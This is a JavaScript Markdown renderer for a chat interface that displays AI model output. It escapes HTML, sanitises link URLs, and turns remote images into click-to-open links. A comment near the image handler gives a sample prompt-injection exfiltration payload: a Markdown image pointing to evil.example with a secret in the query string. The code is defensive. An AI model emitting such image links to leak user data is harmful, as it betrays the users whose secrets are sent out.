// Small, dependency-free Markdown renderer. All text is HTML-escaped first, so model output can't inject markup.
// Optional enhancers, used when loaded: window.hljs (syntax highlighting) and window.katex (math).

export function escapeHtml(s) {
  return String(s).replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[c]);
}

export const PREVIEWABLE = new Set(["html", "svg", "mermaid"]);

function safeUrl(u) {
  const url = u.replace(/&amp;/g, "&").trim();
  return /^(https?:|mailto:)/i.test(url) || /^data:image\//i.test(url) ? escapeHtml(url) : "#";
}

/**
 * Images from the web are NOT loaded automatically: a prompt-injected model could otherwise leak
 * data just by writing ![](https://evil.example/?d=<secret>) — the browser would fetch it at once.
 * They become a link the user can choose to open; inline data: images still show.
 */
function image(alt, u) {
  const url = u.replace(/&amp;/g, "&").trim();
  if (/^data:image\/(png|jpe?g|gif|webp);/i.test(url)) return `<img alt="${alt}" src="${escapeHtml(url)}" style="max-width:100%">`;
  if (!/^https?:/i.test(url)) return alt;
  let host = "";
  try { host = new URL(url).hostname; } catch {}
  return `<a class="ext-img" href="${escapeHtml(url)}" target="_blank" rel="noopener noreferrer" title="Ảnh ngoài — không tự tải để bảo vệ dữ liệu">🖼 ${alt || "Ảnh"} <small>(${escapeHtml(host)})</small></a>`;
}

function inline(text) {
  // text is already HTML-escaped; code spans and math were swapped for placeholders earlier
  return text
    .replace(/!\[([^\]]*)\]\(([^)\s]+)\)/g, (_, alt, u) => image(alt, u))
    .replace(/\[([^\]]+)\]\(([^)\s]+)\)/g, (_, t, u) => `<a href="${safeUrl(u)}" target="_blank" rel="noopener noreferrer">${t}</a>`)
    .replace(/(^|[\s(])(https?:\/\/[^\s<)]+)/g, (_, p, u) => `${p}<a href="${safeUrl(u)}" target="_blank" rel="noopener noreferrer">${u}</a>`)
    .replace(/\*\*([^*]+)\*\*/g, "<strong>$1</strong>")
    .replace(/__([^_]+)__/g, "<strong>$1</strong>")
    .replace(/(^|[^*])\*([^*\n]+)\*/g, "$1<em>$2</em>")
    .replace(/(^|[^\w])_([^_\n]+)_(?!\w)/g, "$1<em>$2</em>")
    .replace(/~~([^~]+)~~/g, "<del>$1</del>")
    .replace(/\[(\d{1,2})\](?![(<])/g, '<sup class="cite" data-n="$1">$1</sup>');
}

function highlight(code, lang) {
  const h = window.hljs;
  if (h && lang && h.getLanguage(lang)) {
    try {
      return h.highlight(code, { language: lang, ignoreIllegals: true }).value;
    } catch {}
  }
  return escapeHtml(code);
}

function codeBlock(lang, code) {
  const l = (lang || "").toLowerCase().split(/\s/)[0];
  const preview = PREVIEWABLE.has(l) || (l === "xml" && /^\s*<svg/i.test(code))
    ? `<button class="cb-preview" type="button">Xem trước</button>` : "";
  return `<div class="codeblock" data-lang="${escapeHtml(l)}"><div class="cb-head"><span>${escapeHtml(l || "code")}</span><span>${preview}<button class="cb-copy" type="button">Sao chép</button></span></div><pre><code class="hljs">${highlight(code, l)}</code></pre></div>`;
}

function splitRow(line) {
  return line.replace(/^\s*\|/, "").replace(/\|\s*$/, "").split("|").map((c) => c.trim());
}

const unescapeHtml = (s) => s.replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&quot;/g, '"').replace(/&#39;/g, "'").replace(/&amp;/g, "&");
const LIST_RE = /^\s*([-*+]|\d+[.)])\s+/;

function blocks(src) {
  const lines = escapeHtml(src).split("\n");
  let html = "";
  let i = 0;
  while (i < lines.length) {
    const line = lines[i];
    if (!line.trim()) { i++; continue; }
    let m;
    if ((m = line.match(/^(#{1,6})\s+(.*)$/))) {
      const n = Math.min(m[1].length + 1, 4);
      html += `<h${n}>${inline(m[2])}</h${n}>`;
      i++;
      continue;
    }
    if (/^\s*([-*_])(\s*\1){2,}\s*$/.test(line)) { html += "<hr>"; i++; continue; }

    if (line.includes("|") && i + 1 < lines.length && /^\s*\|?\s*:?-{2,}:?\s*(\|\s*:?-{2,}:?\s*)*\|?\s*$/.test(lines[i + 1])) {
      const head = splitRow(line);
      i += 2;
      let t = "<table><thead><tr>" + head.map((h) => `<th>${inline(h)}</th>`).join("") + "</tr></thead><tbody>";
      while (i < lines.length && lines[i].includes("|") && lines[i].trim()) {
        t += "<tr>" + splitRow(lines[i]).map((c) => `<td>${inline(c)}</td>`).join("") + "</tr>";
        i++;
      }
      html += t + "</tbody></table>";
      continue;
    }

    if (/^&gt;\s?/.test(line)) {
      const buf = [];
      while (i < lines.length && /^&gt;\s?/.test(lines[i])) buf.push(lines[i++].replace(/^&gt;\s?/, ""));
      html += `<blockquote>${blocks(unescapeHtml(buf.join("\n")))}</blockquote>`;
      continue;
    }

    if (LIST_RE.test(line)) {
      html += list(lines, i, (next) => (i = next));
      continue;
    }

    const buf = [];
    while (i < lines.length && lines[i].trim() && !/^(#{1,6})\s/.test(lines[i]) && !LIST_RE.test(lines[i]) && !/^&gt;/.test(lines[i])) buf.push(lines[i++]);
    html += `<p>${buf.map(inline).join("<br>")}</p>`;
  }
  return html;
}

function list(lines, start, setI) {
  const indentOf = (l) => l.match(/^\s*/)[0].length;
  const baseIndent = indentOf(lines[start]);
  const ordered = /^\s*\d+[.)]/.test(lines[start]);
  const startNum = ordered ? parseInt(lines[start].trim(), 10) : 1;
  let html = ordered ? `<ol${startNum !== 1 ? ` start="${startNum}"` : ""}>` : "<ul>";
  let i = start;
  while (i < lines.length) {
    const l = lines[i];
    if (!l.trim()) {
      if (i + 1 < lines.length && LIST_RE.test(lines[i + 1]) && indentOf(lines[i + 1]) >= baseIndent) { i++; continue; }
      break;
    }
    const ind = indentOf(l);
    const item = l.match(/^\s*([-*+]|\d+[.)])\s+(.*)$/);
    if (!item || ind !== baseIndent) break;
    let body = inline(item[2]);
    i++;
    while (i < lines.length && lines[i].trim() && indentOf(lines[i]) > baseIndent) {
      if (LIST_RE.test(lines[i])) body += list(lines, i, (n) => (i = n));
      else body += "<br>" + inline(lines[i++].trim());
    }
    html += `<li>${body}</li>`;
  }
  setI(i);
  return html + (ordered ? "</ol>" : "</ul>");
}

function renderMath(tex, display) {
  if (window.katex) {
    try {
      return window.katex.renderToString(tex, { displayMode: display, throwOnError: false, output: "htmlAndMathml" });
    } catch {}
  }
  return `<code class="math">${escapeHtml(display ? `$$${tex}$$` : `$${tex}$`)}</code>`;
}

/** Pull out inline code and math before Markdown processing; restored at the end. */
function protect(text, slots) {
  const put = (html) => `\u0001${slots.push(html) - 1}\u0001`;
  return text
    .replace(/`([^`\n]+)`/g, (_, c) => put(`<code>${escapeHtml(c)}</code>`))
    .replace(/\$\$([\s\S]+?)\$\$/g, (_, t) => put(renderMath(t.trim(), true)))
    .replace(/\\\[([\s\S]+?)\\\]/g, (_, t) => put(renderMath(t.trim(), true)))
    .replace(/\\\(([\s\S]+?)\\\)/g, (_, t) => put(renderMath(t.trim(), false)))
    .replace(/(^|[^\\$\w])\$(?!\s)([^$\n]+?)(?<!\s)\$(?![\d\w])/g, (_, p, t) => p + put(renderMath(t, false)));
}

export function renderMarkdown(src) {
  if (!src) return "";
  const parts = src.split(/^\s*```/m); // an unclosed fence while streaming is treated as code
  const slots = [];
  let html = "";
  for (let k = 0; k < parts.length; k++) {
    if (k % 2 === 0) html += blocks(protect(parts[k], slots));
    else {
      const nl = parts[k].indexOf("\n");
      const lang = nl === -1 ? parts[k].trim() : parts[k].slice(0, nl).trim();
      const code = nl === -1 ? "" : parts[k].slice(nl + 1).replace(/\n$/, "");
      html += codeBlock(lang, code);
    }
  }
  return html.replace(/\u0001(\d+)\u0001/g, (_, i) => slots[i]);
}

/** Fenced code blocks of a message, e.g. for the artifacts panel. */
export function extractCodeBlocks(src) {
  const out = [];
  const re = /^\s*```([^\n]*)\n([\s\S]*?)^\s*```/gm;
  let m;
  while ((m = re.exec(src || ""))) out.push({ lang: m[1].trim().toLowerCase().split(/\s/)[0], code: m[2].replace(/\n$/, "") });
  return out;
}

/** Plain text for speech / copying. */
export function toPlainText(md) {
  return (md || "")
    .replace(/```[\s\S]*?```/g, " (đoạn code) ")
    .replace(/`([^`]+)`/g, "$1")
    .replace(/!\[[^\]]*\]\([^)]*\)/g, "")
    .replace(/\[([^\]]+)\]\([^)]*\)/g, "$1")
    .replace(/[#*_>~|]/g, "")
    .replace(/\s+/g, " ")
    .trim();
}
